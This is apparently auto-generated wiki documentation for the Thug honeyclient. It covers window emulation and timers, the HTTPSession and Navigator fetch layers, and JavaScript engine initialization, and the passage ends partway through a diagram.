When JavaScript accesses a property on `window` that has no Python counterpart, `Window.__getattr__` is invoked [thug/DOM/Window.py:184-245](). It:

1. Checks for IE-specific shortcuts (`wscript`, `wsh`, XMLHTTP cache).
2. Evaluates the key in the V8 context: `context.eval(key)`.
3. If the result is a `V8.JSFunction`, wraps it as a `MethodType` and caches it.
4. If the result is a primitive or `V8.JSObject`, caches and returns it.
5. Raises `AttributeError` if the key is not found.

This mechanism allows JavaScript code running inside V8 to define variables and functions on `window` that Python code can later retrieve, and vice versa.

Sources: [thug/DOM/Window.py:184-245]()

---

## Timer Management

### Timer Class

`Window.Timer` is an inner class managing a single deferred or repeating callback [thug/DOM/Window.py:59-118]().

| Attribute | Value | Meaning |
|---|---|---|
| `max_loops` | `3` | Maximum repetitions for a repeating timer |
| `max_timers` | `16` | Maximum concurrent timers before new ones are skipped |
| `delay` | `float(delay) / 1000` | Converts milliseconds to seconds for the scheduler |

`Timer.__init_loops()` computes how many times a repeating timer will fire:
- If `delay == 0`, uses `max_loops - 1`.
- Otherwise: `min(int(0.1 * timeout / delay), max_loops - 1)`.

`Timer.start()` enqueues the timer with Python's `sched` scheduler and blocks on `sched.run()`.

`Timer.execute()` [thug/DOM/Window.py:95-118]():
1. Stops immediately if `len(window.timers) > max_timers` or `not self.running`.
2. Acquires `with self.window.context as ctx`.
3. If `code` is a `V8.JSFunction`, calls it directly. Otherwise calls `ctx.eval(self.code)`.
4. If `repeat` and `loops > 0`, decrements `loops`, re-enqueues itself.

### `setTimeout` and `setInterval`

Both methods follow the same structure [thug/DOM/Window.py:702-764]():

```
setInterval(f, delay, lang)    → Timer(window, f, delay, repeat=True,  lang)
setTimeout(f, delay, lang)     → Timer(window, f, delay, repeat=False, lang)
```

Steps:
1. Increments the feature counter if `features_logging` is on.
2. Raises `TypeError` for IE personality with a falsy `f`.
3. Clamps `delay` to `log.ThugOpts.delay` if a global delay limit is set.
4. Creates a `Window.Timer`, appends it to `self.timers`, calls `timer.start()`.
5. Returns `len(self.timers) - 1` as the timer ID.

`clearTimeout(id)` and `clearInterval(id)` both call `self.timers[id].stop()` [thug/DOM/Window.py:422-448]().

**Diagram: Timer lifecycle**

```mermaid
sequenceDiagram
    participant JS as "JavaScript (V8)"
    participant W as "Window"
    participant T as "Window.Timer"
    participant S as "sched (Python)"

    JS->>W: "setTimeout(fn, 500)"
    W->>T: "Timer(window, fn, 500, repeat=False)"
    W->>T: "timer.start()"
    T->>S: "sched.enter(0.5, 1, execute)"
    S->>T: "execute() [after delay]"
    T->>W: "with window.context as ctx"
    T->>W: "ctx.eval(code) or fn()"
    Note over T: "repeat=False → done"
    W->>JS: "timer ID returned"
```

Sources: [thug/DOM/Window.py:59-118](), [thug/DOM/Window.py:702-764](), [thug/DOM/Window.py:422-448]()

---

## Window Navigation and Child Windows

### `window.open`

`Window.open` (defined in the untruncated part of `Window.py`, called at [thug/DOM/Window.py:548]() in `home()`) fetches the target URL via `self._navigator.fetch()` using `redirect_type="window open"` and creates a new `Window` instance for the response content.

### `do_window_open` in DFT

`DFT.do_window_open` creates a new `Window` from fetched content and is the mechanism used when the DFT processes forms, frames, and iframes [thug/DOM/DFT.py:1020-1021]():

```python
window = self.do_window_open(_action, response.content)
self.run_dft(window, forms=self.forms)
```

After creating the child `Window`, `DFT.run_dft` is called recursively on it, processing the new document's DOM with its own DFT instance. This is how Thug handles multi-document analysis without requiring actual browser rendering.

**Diagram: Child window creation flow**

```mermaid
flowchart TD
    DFT1["DFT (parent document)"]
    DOH["DFT.do_handle_form()\nor DFT.handle_frame()\nor DFT.handle_iframe()"]
    FETCH["Navigator.fetch(url, redirect_type=...)"]
    DOW["DFT.do_window_open(url, content)"]
    WIN2["Window (child)\n  url = fetched URL\n  doc = new W3C document\n  parent = parent Window\n  navigator = shared Navigator"]
    DFT2["DFT (child document)\n  run_dft(window)"]
    SCRIPTS["handle_script()\nevalScript()\nsetTimeout() ..."]

    DFT1 --> DOH
    DOH --> FETCH
    FETCH --> DOW
    DOW --> WIN2
    WIN2 --> DFT2
    DFT2 --> SCRIPTS
```

Sources: [thug/DOM/DFT.py:1020-1021](), [thug/DOM/Window.py:120-182]()

---

## Window Properties Reference

### Navigation and Frame Properties

| Property | Type | Description |
|---|---|---|
| `window` / `self` / `this` | `Window` | Self-references for JavaScript compatibility |
| `top` | `Window` | Topmost window; defaults to `self` unless set in constructor |
| `parent` | `Window` | Parent window; defaults to `self` for top-level |
| `opener` | `Window` or `None` | The window that called `open()` to create this one |
| `frames` | `HTMLCollection` | All `<frame>` and `<iframe>` elements in the document |
| `length` | `int` | Count of frames/iframes |
| `closed` | `bool` | `True` after `window.close()` is called |

### DOM and Location

| Property | Type | Description |
|---|---|---|
| `document` | `HTMLDocument` | The W3C document (set per-personality) |
| `location` | `Location` | The `Location` object; assigning triggers navigation |
| `history` | `History` | The `History` object |
| `navigator` | `Navigator` | The `Navigator` object |
| `screen` | `Screen` | The `Screen` object (800×600×32 by default) |

### Geometry

| Property | Value |
|---|---|
| `innerWidth` / `outerWidth` | 800 (default) |
| `innerHeight` / `outerHeight` | 600 (default) |
| `screenLeft` / `screenX` | 0 |
| `screenTop` / `screenY` | Random 0–30 |
| `pageXOffset` / `pageYOffset` | 0 |

Sources: [thug/DOM/Window.py:247-354]()

---

## Emulated Window Methods

### Dialog Methods

| Method | Behavior |
|---|---|
| `alert(text)` | Classifies text via `TextClassifier`, logs as warning |
| `confirm(text)` | Classifies text, returns `True` (simulates "OK") |
| `prompt(text, default)` | Classifies text, returns `defaultText` or `""` |
| `dump(text)` | Classifies text, calls `alert` |

### IE-Specific Methods

| Method | Behavior |
|---|---|
| `_execScript(code, language)` | Evaluates JS via `eval()`, delegates VBS to `DFT.handle_vbscript_text()` |
| `_attachEvent(sEvent, fpNotify)` | Sets `self.<event_lower> = fpNotify` |
| `_detachEvent(sEvent, fpNotify)` | Removes the handler if it matches |
| `_navigate(location)` | Sets `self.location = location` |
| `_CollectGarbage()` | No-op |

### Storage and Events (non-IE)

| Method | Behavior |
|---|---|
| `_addEventListener(type, listener)` | Sets `self.on<type> = listener` |
| `_removeEventListener(type, listener)` | Removes if it matches |

Sources: [thug/DOM/Window.py:363-814]()

---

## Window–DFT Delegation Summary

`Window` and `DFT` form a mutually referencing pair. The diagram below shows which component is responsible for each category of action.

**Diagram: Responsibility boundary between Window and DFT**

```mermaid
flowchart LR
    subgraph WIN["Window (thug/DOM/Window.py)"]
        direction TB
        W1["evalScript() — JS execution"]
        W2["setTimeout/setInterval — timers"]
        W3["open() — new window"]
        W4["alert/confirm/prompt — dialogs"]
        W5["context — V8 JSContext"]
        W6["__getattr__ — JS property fallback"]
    end

    subgraph DFT["DFT (thug/DOM/DFT.py)"]
        direction TB
        D1["handle_script() → evalScript()"]
        D2["handle_frame/iframe → do_window_open()"]
        D3["handle_events() — event dispatch"]
        D4["run_dft() — main traversal loop"]
        D5["handle_object/embed/applet"]
        D6["handle_form → do_window_open()"]
    end

    D1 -->|"calls"| W1
    D2 -->|"creates"| WIN
    D6 -->|"creates"| WIN
    W3 -->|"triggers"| D4
    W5 -->|"shared by"| DFT
```

- `DFT` calls `window.evalScript()` when it encounters `<script>` tags, JScript.Encode content, or inline event handlers [thug/DOM/DFT.py:710](), [thug/DOM/DFT.py:886]().
- `DFT` calls `window._navigator.fetch()` to load external resources; the result feeds back into new `Window`/`DFT` pairs.
- `Window.context` is the single V8 context shared within a document — DFT accesses it directly via `self.window.context` [thug/DOM/DFT.py:134-138]().

Sources: [thug/DOM/DFT.py:96-138](), [thug/DOM/DFT.py:862-889](), [thug/DOM/Window.py:1028-1035]()

---

# Page: HTTP Session and Networking

# HTTP Session and Networking

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/Analysis/test_Honeyagent.py](tests/Analysis/test_Honeyagent.py)
- [tests/DOM/test_HTTPSession.py](tests/DOM/test_HTTPSession.py)
- [tests/DOM/test_JSInspector.py](tests/DOM/test_JSInspector.py)
- [tests/DOM/test_Location.py](tests/DOM/test_Location.py)
- [tests/DOM/test_MimeTypes.py](tests/DOM/test_MimeTypes.py)
- [tests/DOM/test_Personality.py](tests/DOM/test_Personality.py)
- [tests/DOM/test_SchemeHandler.py](tests/DOM/test_SchemeHandler.py)
- [tests/Logging/modules/__init__.py](tests/Logging/modules/__init__.py)
- [tests/Logging/modules/test_ElasticSearch.py](tests/Logging/modules/test_ElasticSearch.py)
- [tests/Logging/modules/test_JSON.py](tests/Logging/modules/test_JSON.py)
- [tests/Logging/modules/test_MongoDB.py](tests/Logging/modules/test_MongoDB.py)
- [tests/Logging/test_BaseLogging.py](tests/Logging/test_BaseLogging.py)
- [tests/Logging/test_ThugLogging.py](tests/Logging/test_ThugLogging.py)
- [tests/ThugAPI/test_ThugOpts.py](tests/ThugAPI/test_ThugOpts.py)
- [tests/ThugAPI/test_Watchdog.py](tests/ThugAPI/test_Watchdog.py)
- [thug/DOM/DFT.py](thug/DOM/DFT.py)
- [thug/DOM/HTTPSession.py](thug/DOM/HTTPSession.py)
- [thug/DOM/Location.py](thug/DOM/Location.py)
- [thug/DOM/Navigator.py](thug/DOM/Navigator.py)
- [thug/DOM/Window.py](thug/DOM/Window.py)

</details>



This page documents the networking layer used during Thug analysis sessions: URL normalization, proxy configuration, request header construction, redirect tracking, response processing, and the two-tier fetch interface exposed to the rest of the engine.

For information on how fetched content is classified and dispatched based on MIME type, see [MIME Content Handling](#5.3). For how the analysis engine consumes the fetch interface to load scripts, objects, and frames, see [Dynamic Feature Tracking (DFT)](#4.1).

---

## Architecture Overview

The networking layer is split across two classes with distinct responsibilities.

**`HTTPSession`** ([thug/DOM/HTTPSession.py]()) is the transport layer: it owns the `requests.Session`, constructs headers, handles proxies, and executes raw HTTP requests.

**`Navigator`** ([thug/DOM/Navigator.py]()) is the orchestration layer: it validates URLs, tracks redirections, logs connections and behavior, computes content hashes, and dispatches responses to `MIMEHandler`.

All calls from `DFT`, `Window`, and `Location` go through `Navigator.fetch`, which in turn calls `HTTPSession.fetch`.

**Two-tier fetch architecture**

```mermaid
graph TD
    DFT["DFT\n(script/embed/object/frame)"] -->|"navigator.fetch(url, redirect_type=...)"| NAV["Navigator.fetch\nthug/DOM/Navigator.py"]
    WIN["Window.open / Location.href"] -->|"navigator.fetch(url, ...)"| NAV
    NAV -->|"HTTPSession.fetch(url, method, window, personality, headers, body)"| SESS["HTTPSession.fetch\nthug/DOM/HTTPSession.py"]
    SESS -->|"session.get / session.post"| REQ["requests.Session"]
    NAV -->|"log_connection / log_location / log_redirect"| LOGGING["ThugLogging"]
    NAV -->|"get_handler(ctype)"| MIME["MIMEHandler"]
    SESS -->|"log_certificate"| LOGGING
```

Sources: [thug/DOM/HTTPSession.py:274-334](), [thug/DOM/Navigator.py:283-459](), [thug/DOM/DFT.py:790-814]()

---

## HTTPSession Class

### Initialization and Proxy Setup

`HTTPSession.__init__` ([thug/DOM/HTTPSession.py:34-41]()) accepts an optional `proxy` string. If `None`, it reads `log.ThugOpts.proxy`. It calls `__init_download_prevention` and `__init_session`.

`__init_session` creates a `requests.Session` and calls `__init_proxy`.

**Proxy initialization sequence**

```mermaid
flowchart TD
    A["HTTPSession.__init__(proxy)"] --> B["__init_download_prevention()"]
    A --> C["__init_session(proxy)"]
    C --> D["requests.Session()"]
    C --> E["__init_proxy(proxy)"]
    E --> F{"proxy is None?"}
    F -->|"yes"| G["return (no proxy)"]
    F -->|"no"| H["__do_init_proxy(proxy)"]
    H --> I["urllib.parse.urlparse(proxy)"]
    I --> J{"scheme valid?\nhttp / socks4 / socks5"}
    J -->|"no"| K["log.critical + sys.exit(0)"]
    J -->|"yes"| L["__check_proxy_alive(hostname, port)"]
    L --> M{"alive?"}
    M -->|"no"| N["log.critical\nraise ValueError or sys.exit"]
    M -->|"yes"| O["session.proxies = {http: proxy, https: proxy}"]
```

Sources: [thug/DOM/HTTPSession.py:34-83]()

`__check_proxy_alive` opens a raw TCP socket with `socket.create_connection` using `log.ThugOpts.proxy_connect_timeout`. If the proxy is unreachable, the behavior depends on `log.ThugOpts.raise_for_proxy`: either a `ValueError` is raised (testable) or `sys.exit(0)` is called.

Supported proxy schemes:

| Scheme | Notes |
|--------|-------|
| `http` | Standard HTTP proxy |
| `socks4` | SOCKS4 proxy |
| `socks5` | SOCKS5 proxy |

Sources: [thug/DOM/HTTPSession.py:43-79](), [tests/DOM/test_HTTPSession.py:27-41]()

---

### URL Normalization

`HTTPSession.normalize_url(window, url)` is the central normalization pipeline. It is called by `Navigator.fetch` before any HTTP request is made, and also directly by `DFT.do_handle_form` and `Location.set_href`.

**normalize_url pipeline**

```mermaid
flowchart TD
    A["normalize_url(window, url)"] --> B["url.strip()"]
    B --> C{"starts with 'url=' or\nis_data_uri or is_blob_uri?"}
    C -->|"yes"| D["return url as-is"]
    C -->|"no"| E{"starts with '#'?"}
    E -->|"yes"| F["log warning, return None"]
    E -->|"no"| G{"broken_url option set?"}
    G -->|"yes"| H["_check_compatibility(url)\nfix http:/foo -> http://foo"]
    G -->|"no"| I["skip"]
    H --> J["_normalize_protocol_relative_url(window, url)\n// -> http: or https:"]
    I --> J
    J --> K["urllib.parse.quote(url, safe=...)"]
    K --> L["urllib.parse.urlparse(url)"]
    L --> M{"scheme handler registered?\nlog.SchemeHandler.handle_<scheme>"}
    M -->|"yes"| N["call handler(window, url), return None"]
    M -->|"no"| O{"netloc empty and base_url known?"}
    O -->|"yes"| P["urllib.parse.urljoin(base_url, url)\nlog URL translation warning"]
    O -->|"no"| Q["return url"]
```

Key helpers:

| Method | Purpose |
|--------|---------|
| `_normalize_protocol_relative_url` | Converts `//example.com` to `http://example.com` or `https://example.com` using `window.url` scheme |
| `_normalize_query_fragment_url` | Strips fragment, normalizes query string parameter values |
| `_is_compatible` / `_check_compatibility` | Detects and repairs `http:/foo` (single-slash) broken URLs |
| `is_data_uri` | Returns `True` if URL starts with `data:` |
| `is_blob_uri` | Returns `True` if URL starts with `blob:` |

Base URL resolution uses `log.last_url` first, falling back to `window.url`, choosing whichever has a non-empty scheme.

Sources: [thug/DOM/HTTPSession.py:97-215]()

---

### Download Prevention

`__init_download_prevention` ([thug/DOM/HTTPSession.py:85-95]()) builds a tuple of blocked MIME type prefixes based on `log.ThugOpts.download_prevent` and `log.ThugOpts.image_processing`.

`is_download_prevented(mimetype)` returns `True` if the given content-type starts with any blocked prefix.

| Condition | Blocked MIME prefixes |
|-----------|----------------------|
| `download_prevent=True` | `audio/`, `video/` |
| `download_prevent=True` and `image_processing=False` | `audio/`, `video/`, `image/` |

Sources: [thug/DOM/HTTPSession.py:85-133]()

---

### Request Header Construction

`build_http_headers(window, personality, headers)` ([thug/DOM/HTTPSession.py:228-249]()) produces the HTTP headers sent with every request.

| Header | Value |
|--------|-------|
| `Cache-Control` | `no-cache` |
| `Accept-Language` | `en-US` |
| `Accept` | `*/*` |
| `User-Agent` | `personality` string (from `Navigator.userAgent`) |
| `Referer` | `window.url` if not `about:blank` |

Any headers passed by the caller (e.g. `Content-Type`, `x-flash-version`, `Connection`) are merged on top of these defaults.

Sources: [thug/DOM/HTTPSession.py:228-249]()

---

### SSL Certificate Logging

`fetch_ssl_certificate(url)` ([thug/DOM/HTTPSession.py:251-272]()) is called from `Navigator.fetch` for HTTPS URLs when `log.ThugOpts.cert_logging` is enabled.

1. Parses the URL to extract hostname and port (default 443).
2. Checks `log.ThugLogging.ssl_certs` cache to avoid duplicate fetches.
3. Retrieves the certificate with `ssl.get_server_certificate`.
4. Stores in cache and calls `log.ThugLogging.log_certificate(url, certificate)`.

Sources: [thug/DOM/HTTPSession.py:251-272]()

---

### Low-Level fetch

`HTTPSession.fetch(url, method, window, personality, headers, body)` ([thug/DOM/HTTPSession.py:274-334]()) is the raw HTTP transport.

**Steps:**

1. Passes `url` through `log.URLClassifier.filter(url)` — returns `None` if filtered.
2. If `is_data_uri`: delegates to `log.DFT._handle_data_uri(url)`, returns `None`.
3. If `is_blob_uri`: delegates to `log.DFT._handle_blob_uri(url)`, returns `None`.
4. Checks the `AsyncPrefetcher` for a pre-fetched response.
5. If no async result, calls `build_http_headers` and issues the request via `requests.Session` with `timeout=log.ThugOpts.connect_timeout`, `verify=log.ThugOpts.ssl_verify`, `stream=True`.
6. On `requests.ConnectionError`, logs a warning and re-raises.
7. Returns `None` if `response.ok` is `False`.
8. Increments `self.filecount`, adds URL to `log.ThugLogging.retrieved_urls`.
9. If `web_tracking` enabled, calls `log.WebTracking.inspect_response(response)`.
10. Returns the `response` object.

Sources: [thug/DOM/HTTPSession.py:274-334]()

---

### Threshold and Cookie Management

`threshold_expired(url)` ([thug/DOM/HTTPSession.py:336-346]()) returns `True` when `self.filecount >= log.ThugOpts.threshold` (if threshold is non-zero). On expiry it calls `log.ThugLogging.log_location` with an error flag.

The `cookies` property ([thug/DOM/HTTPSession.py:355-361]()) exposes `session.cookies`. The getter returns the `RequestsCookieJar`; the setter calls `session.cookies.set(name, value)`.

Sources: [thug/DOM/HTTPSession.py:336-362]()

---

## Navigator.fetch — The High-Level Interface

`Navigator.fetch` ([thug/DOM/Navigator.py:283-459]()) is the single entry point for all content retrieval in the analysis engine.

**Full fetch orchestration flow**

```mermaid
flowchart TD
    A["Navigator.fetch(url, method, headers, body,\nredirect_type, params, snippet,\ndisable_download_prevention)"] --> B["log.URLClassifier.classify(url)"]
    B --> C{"log.HTTPSession.no_fetch?"}
    C -->|"yes"| D["raise FetchForbidden"]
    C -->|"no"| E{"log.HTTPSession.about_blank(url)?"}
    E -->|"yes"| F["raise AboutBlank"]
    E -->|"no"| G["log.HTTPSession.normalize_url(window, url)"]
    G --> H{"url is None?"}
    H -->|"yes"| I["raise InvalidUrl"]
    H -->|"no"| J{"redirect_type set?"}
    J -->|"yes"| K["Redirection loop detection\nThugLogging.redirections[url,last_url] += 1\n> 10 -> return None\ncheck_redirection_loop_url_params"]
    K --> L["log_connection(last_url, url, redirect_type)\nadd_behavior_warn(redirection notice)"]
    J -->|"no"| M["log_connection(last_url, url, 'unknown')"]
    L --> N{"threshold_expired?"}
    M --> N
    N -->|"yes"| O["raise ThresholdExpired"]
    N -->|"no"| P["log.HTTPSession.fetch(url, method, window,\nself.userAgent, headers, body)"]
    P --> Q{"response is None?"}
    Q -->|"yes"| R["return None"]
    Q -->|"no"| S["log behavior: HTTP URL, Status, Referer"]
    S --> T["update window.url / log.last_url"]
    T --> U["log.ThugLogging.log_redirect(response, window)"]
    U --> V["check download prevention"]
    V --> W["compute MD5 / SHA256 / ssdeep / magic MIME"]
    W --> X["log behavior: Content-type, MD5"]
    X --> Y["log_location / store_content / log_file"]
    Y --> Z["Screenshot.run(window, url, response, ctype)"]
    Z --> AA["MIMEHandler.get_handler(ctype or mtype)"]
    AA --> AB["return response"]
```

Sources: [thug/DOM/Navigator.py:283-459]()

---

### Redirect Loop Detection

`Navigator.fetch` maintains `log.ThugLogging.redirections`, a `dict` keyed by `(url, last_url)` tuples. Each time the same `(url, last_url)` pair is seen, the counter increments. If it exceeds 10, `None` is returned silently.

For redirections of type `frame`, `iframe`, `http-redirect`, or `meta`, `check_equal_urls` is also applied: if the target URL is the same as the last URL (after unquoting), the fetch is skipped with a behavior warning.

`check_redirection_loop_url_params` additionally detects loops by inspecting query string parameters: if any parameter name appears more than 10 times in the URL, it is treated as a loop.

Sources: [thug/DOM/Navigator.py:319-353]()

---

### `last_url` Tracking

The variable `log.last_url` tracks the most recently fetched URL. `Navigator.fetch` updates it for `redirect_type` values of `None`, `"window open"`, `"iframe"`, `"http-redirect"`, and `"meta"`. `log.last_url_fetched` is always set to `response.url` (which may differ from the requested URL due to server-side redirects).

Sources: [thug/DOM/Navigator.py:384-401]()

---

### Response Processing

After a successful fetch, `Navigator.fetch` performs the following in sequence:

| Step | Code entity |
|------|-------------|
| Log HTTP status and referer | `ThugLogging.add_behavior_warn` |
| Optionally update `window.url` | For `window open`, `http-redirect`, `meta` types |
| Follow HTTP redirects | `ThugLogging.log_redirect(response, window)` |
| Check download prevention | `HTTPSession.is_download_prevented(ctype)` |
| Compute content hashes | `hashlib.md5`, `hashlib.sha256`, `ssdeep.hash` |
| Detect MIME via magic | `log.Magic.get_mime(response.content)` |
| Log content type and MD5 | `ThugLogging.add_behavior_warn` |
| Record location | `ThugLogging.log_location(url, data)` |
| Persist content to disk | `ThugLogging.store_content(mime_base, md5, content)` |
| Log file sample | `ThugLogging.log_file(content, url, params)` |
| Take screenshot | `ThugLogging.Screenshot.run(window, url, response, ctype)` |
| Dispatch to MIME handler | `MIMEHandler.get_handler(ctype or mtype)` |

Sources: [thug/DOM/Navigator.py:376-459]()

---

## How DFT Calls Navigator.fetch

`DFT` calls `self.window._navigator.fetch(...)` with a `redirect_type` string that identifies the HTML element or mechanism triggering the request. This string is recorded in the connection log.

| DFT method | `redirect_type` value |
|------------|----------------------|
| `handle_external_javascript` | `"script src"` |
| `handle_object` (codebase) | `"object codebase"` |
| `handle_object` (data attr) | `"object data"` |
| `handle_embed` | `"embed"` |
| `handle_applet` | `"applet"` |
| `do_handle_params` | `"params"` |
| `_handle_jnlp` | `"JNLP"` |
| `do_handle_form` | `"form"` |
| `handle_vbscript_text` | `"VBS embedded URL"` |

When `redirect_type` is `None`, the connection is logged with method `"unknown"`. The `redirect_type` string also controls which URL-equality checks are applied before the fetch proceeds.

Sources: [thug/DOM/DFT.py:791-791](), [thug/DOM/DFT.py:503-507](), [thug/DOM/DFT.py:596-598](), [thug/DOM/DFT.py:1062-1063](), [thug/DOM/DFT.py:1003-1009](), [thug/DOM/DFT.py:927-930]()

---

## URI Type Detection and Special Handling

`HTTPSession` provides three static/instance predicates for identifying special URL forms:

| Method | Trigger | Action |
|--------|---------|--------|
| `is_data_uri(url)` | `data:` prefix | `HTTPSession.fetch` delegates to `DFT._handle_data_uri` |
| `is_blob_uri(url)` | `blob:` prefix | `HTTPSession.fetch` delegates to `DFT._handle_blob_uri` |
| `normalize_url` with `#` prefix | Anchor-only | Returns `None`, fetch is skipped |

`normalize_url` also passes any URL with a registered scheme handler to `log.SchemeHandler.handle_<scheme>`. For example, `hcp:` scheme URLs are intercepted by `SchemeHandler.handle_hcp` before a network request is made.

Sources: [thug/DOM/HTTPSession.py:136-153](), [thug/DOM/HTTPSession.py:199-215]()

---

## Exception Types

`Navigator.fetch` raises structured exceptions from `thug/DOM/HTTPSessionException.py` rather than returning sentinel values for control-flow conditions.

| Exception | Raised when |
|-----------|------------|
| `FetchForbidden` | `log.HTTPSession.no_fetch` is `True` (CLI `-x` flag) |
| `AboutBlank` | URL is `"about:blank"` |
| `InvalidUrl` | `normalize_url` returns `None` |
| `ThresholdExpired` | `filecount >= log.ThugOpts.threshold` |

Callers in `DFT` wrap `navigator.fetch` in broad `except Exception` blocks and log a warning, allowing the analysis to continue past fetch failures.

Sources: [thug/DOM/Navigator.py:29-33](), [thug/DOM/Navigator.py:299-368]()

---

## Configuration Options Affecting Networking

The following `ThugOpts` fields directly influence `HTTPSession` and `Navigator` behavior:

| Option | Effect |
|--------|--------|
| `proxy` | Proxy URL (`http://`, `socks4://`, `socks5://`) |
| `proxy_connect_timeout` | Timeout for proxy liveness check |
| `connect_timeout` | Per-request connection timeout passed to `requests` |
| `ssl_verify` | Passed as `verify=` to `requests` |
| `no_fetch` | Disables all remote fetches (raises `FetchForbidden`) |
| `threshold` | Maximum number of files to fetch before raising `ThresholdExpired` |
| `broken_url` | Enables `_check_compatibility` to fix single-slash URLs |
| `download_prevent` | Enables MIME-type-based response blocking |
| `image_processing` | If `False`, also blocks `image/` MIME types when `download_prevent` is set |
| `cert_logging` | Enables SSL certificate retrieval and logging |
| `web_tracking` | Enables `WebTracking.inspect_response` on each response |
| `raise_for_proxy` | If `True`, raises `ValueError` instead of `sys.exit` on proxy unavailability |

Sources: [thug/DOM/HTTPSession.py:34-95](), [tests/ThugAPI/test_ThugOpts.py:31-47](), [tests/DOM/test_HTTPSession.py:27-41]()

---

# Page: JavaScript Engine

# JavaScript Engine

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [thug/DOM/DFT.py](thug/DOM/DFT.py)
- [thug/DOM/HTTPSession.py](thug/DOM/HTTPSession.py)
- [thug/DOM/JSEngine.py](thug/DOM/JSEngine.py)
- [thug/DOM/Navigator.py](thug/DOM/Navigator.py)
- [thug/DOM/Window.py](thug/DOM/Window.py)
- [thug/conf/scripts/atob.js](thug/conf/scripts/atob.js)
- [thug/conf/scripts/btoa.js](thug/conf/scripts/btoa.js)

</details>



## Purpose and Scope

This page documents the `JSEngine` class in `thug/DOM/JSEngine.py`, which wraps the STPyV8/V8 JavaScript runtime used throughout Thug's analysis pipeline. It covers context initialization, utility script loading, browser-personality-driven builtin configuration, and JS hook loading.

For how JavaScript is evaluated within the browser emulation context, see [Window and JavaScript Execution (4.2)](#4.2). For the JS hooks interception system (`eval`/`write` interception), see [JavaScript Hooks (9.2)](#9.2).

---

## Architecture Overview

`JSEngine` is instantiated once per Thug session and registered globally as `log.JSEngine`. It is the single point of access to the V8 runtime. The `Window` class triggers context creation lazily on first access of its `context` property.

**Diagram: JSEngine in the analysis pipeline**

```mermaid
flowchart TD
    W["Window.__init__"]
    CTX["Window.context (property)"]
    INIT["log.JSEngine.init_context(window)"]
    V8CTX["V8.JSContext(window)"]
    SCRIPTS["init_scripts()"]
    HOOKS["init_hooks(ctxt)"]
    SYMS["init_symbols()"]
    EVAL["ctxt.eval(script)"]

    W --> CTX
    CTX --> INIT
    INIT --> V8CTX
    INIT --> SCRIPTS
    INIT --> SYMS
    SCRIPTS --> HOOKS
    V8CTX --> EVAL
    HOOKS --> EVAL
```

Sources: [thug/DOM/JSEngine.py:243-247](), [thug/DOM/Window.py:1028-1035]()

---

## Engine Selection and Configuration

At construction time, `JSEngine.__init__` calls `init_config()` and `init_engine()`. These read `thug.conf` from `log.configuration_path` to determine which backend to use.

[thug/DOM/JSEngine.py:94-101]()

The `[jsengine]` section of `thug.conf` must contain an `engine` key. Currently the only supported value is `v8`. The value is stored as `self.engine` and used to dispatch to engine-specific methods via `getattr` patterns throughout the class (e.g., `init_{engine}_context`, `init_{engine}_symbols`).

The import at the top of the file attempts `STPyV8` first, falling back to `PyV8` if unavailable:

[thug/DOM/JSEngine.py:23-27]()

---

## Context Initialization

The public entry point is `init_context(window)`:

[thug/DOM/JSEngine.py:243-247]()

This calls three sub-steps in order:

| Step | Method | Effect |
|---|---|---|
| 1 | `do_init_context(window)` | Creates the V8 context with `window` as the global object |
| 2 | `init_scripts()` | Loads all utility JS scripts into the context |
| 3 | `init_symbols()` | Binds engine-level symbols (e.g., `terminateAllThreads`) |

### V8 Context Creation

`init_v8_context(window)` instantiates `V8.JSContext` with the `Window` object as the global, and sets a 1 MB stack limit:

[thug/DOM/JSEngine.py:106-108]()

Passing `window` as the global means all properties and methods on the `Window` instance are directly accessible from JavaScript as top-level globals — this is how `document`, `alert`, `setTimeout`, etc. become available.

---

## Utility Script Loading

`init_scripts()` opens a `with self._context` block and calls each loader in sequence:

[thug/DOM/JSEngine.py:219-229]()

**Diagram: Script loading sequence**

```mermaid
sequenceDiagram
    participant E as "JSEngine.init_scripts()"
    participant C as "V8.JSContext (ctxt)"
    participant FS as "thug.__scripts_path__"

    E->>C: "init_scripts_thug → thug.js"
    E->>C: "init_scripts_atob → atob.js"
    E->>C: "init_scripts_btoa → btoa.js"
    E->>C: "init_scripts_storage → storage.js (IE < 8 only)"
    E->>C: "init_scripts_date → date.js (IE < 9 only)"
    E->>C: "init_scripts_builtin → remove/stub ES6 builtins"
    E->>C: "init_scripts_message_event → message-event.js (IE or older Firefox)"
    E->>C: "init_hooks → user hooks + eval.js + write.js"
```

Sources: [thug/DOM/JSEngine.py:115-229]()

### Script Descriptions

| Script | File | Condition | Purpose |
|---|---|---|---|
| `thug.js` | `thug.__scripts_path__/thug.js` | Always | Thug-specific JavaScript utilities |
| `atob.js` | `thug.__scripts_path__/atob.js` | Always | Spec-compliant `atob()` implementation |
| `btoa.js` | `thug.__scripts_path__/btoa.js` | Always | Spec-compliant `btoa()` implementation |
| `storage.js` | `thug.__scripts_path__/storage.js` | IE personality, major version < 8 | localStorage/sessionStorage polyfill |
| `date.js` | `thug.__scripts_path__/date.js` | IE personality, major version < 9 | Date object polyfill |
| `message-event.js` | `thug.__scripts_path__/message-event.js` | IE, or Firefox ≤ 26 | MessageEvent polyfill |

Sources: [thug/DOM/JSEngine.py:115-172]()

#### atob / btoa

Both `atob.js` and `btoa.js` implement the Base64 encode/decode functions as defined by the HTML and Infra specs, extracted from the `abab` package. They are loaded unconditionally into every context so that `atob()` and `btoa()` are always available regardless of what V8 natively provides.

Sources: [thug/conf/scripts/atob.js:1-103](), [thug/conf/scripts/btoa.js:1-65]()

---

## ES6 Builtin Gating

V8 provides modern ES6 builtins (`Map`, `Set`, `WeakMap`, `WeakSet`) unconditionally, but real browsers added these features at different version milestones. `JSEngine` removes or stubs them based on the emulated browser personality.

The `builtins` tuple names the four objects:

[thug/DOM/JSEngine.py:34-39]()

The `builtin_map` property returns a list of dictionaries — one per browser type — specifying the minimum browser major version at which each builtin (and its iterator/`forEach` support) became available:

[thug/DOM/JSEngine.py:46-92]()

**Diagram: Builtin version gating logic**

```mermaid
flowchart TD
    BM["init_scripts_builtin(ctxt)"]
    ITER["builtin_map items"]
    MATCH["item.method() is True?"]
    DO["do_init_scripts_builtin(ctxt, item)"]
    CHK["browserMajorVersion < min_X?"]
    UNDEF["undefine_object(ctxt, jso)"]
    CHKITER["browserMajorVersion < min_X_iter?"]
    UNDEFITER["undefine_object_iter(ctxt, jso)"]

    BM --> ITER
    ITER --> MATCH
    MATCH -->|"Yes"| DO
